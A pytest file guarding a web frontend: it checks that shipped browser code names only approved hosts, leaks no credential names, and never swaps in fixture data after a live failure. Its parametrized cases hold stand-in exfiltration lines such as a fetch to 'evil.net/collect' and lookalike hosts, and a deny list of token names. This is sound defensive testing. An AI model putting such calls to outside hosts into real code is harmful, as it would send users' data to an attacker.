from __future__ import annotations

from pathlib import Path
import re

import pytest


ROOT = Path(__file__).resolve().parents[1]
WEB = ROOT / "web"

# Every host written into code that ships: form placeholders, the operator sample, and the address a
# visitor types ("example.com" becomes "https://example.com"), and the bot check, which the CSP also names.
# Add to this list only with a reason.
SHIPPED_HOSTS = {"site.example", "northstar.example", "${trimmed}", "challenges.cloudflare.com"}
# RFC 2606 and RFC 6761 reserve these, so a test can name them and never reach a real website.
RESERVED = re.compile(r"(?:[a-z0-9-]+\.)*(?:example\.(?:com|net|org)|[a-z0-9-]+\.(?:example|test|invalid))")


def _hosts(source: str) -> set[str]:
    """Whole hosts, so that example.com.evil.net can't pass as example.com."""

    return set(re.findall(r"""(?:https?:|["'`(])//([^\s"'`/)<>?#]+)""", source))


def _web_sources() -> tuple[str, str]:
    files = [path for path in (WEB / "src").rglob("*") if path.suffix in {".ts", ".tsx", ".css"}]
    tests = [path for path in files if ".test." in path.name or path.name == "testing.ts"]
    shipped = [*(path for path in files if path not in tests), WEB / "index.html"]
    return tuple("\n".join(path.read_text(encoding="utf-8") for path in group) for group in (shipped, tests))  # type: ignore[return-value]


def test_browser_source_uses_same_origin_and_contains_no_server_credentials() -> None:
    shipped, tests = _web_sources()
    assert 'credentials: "same-origin"' in shipped
    for forbidden in ("Authorization", "API_ACCESS_TOKEN", "GEMINI_API_KEY", "dangerouslySetInnerHTML"):
        assert forbidden not in shipped + tests
    assert _hosts(shipped) == SHIPPED_HOSTS
    assert [host for host in _hosts(tests) if not RESERVED.fullmatch(host)] == []


@pytest.mark.parametrize(
    "source",
    [
        'fetch("https://evil.net/collect")',
        'fetch("https://example.com.evil.net")',
        'fetch("https://a.test.evil.net/x")',
        "fetch(`https://${host}/x`)",
        'fetch("//evil.net/x")',
        'fetch("https://user@evil.net")',
    ],
)
def test_the_outside_host_check_is_not_fooled_by_lookalikes(source: str) -> None:
    (host,) = _hosts(source)
    assert host not in SHIPPED_HOSTS and not RESERVED.fullmatch(host)


def test_web_error_handling_never_falls_back_to_fixture_after_live_failure() -> None:
    source = (ROOT / "web" / "src" / "app" / "App.tsx").read_text(encoding="utf-8")
    assert "loadLocalFixture()" in source
    assert 'route.source === "demo"' in source
    assert 'const liveReport: AnalysisReport = { source: "live", analysis };' in source
    assert "setReport(liveReport)" in source
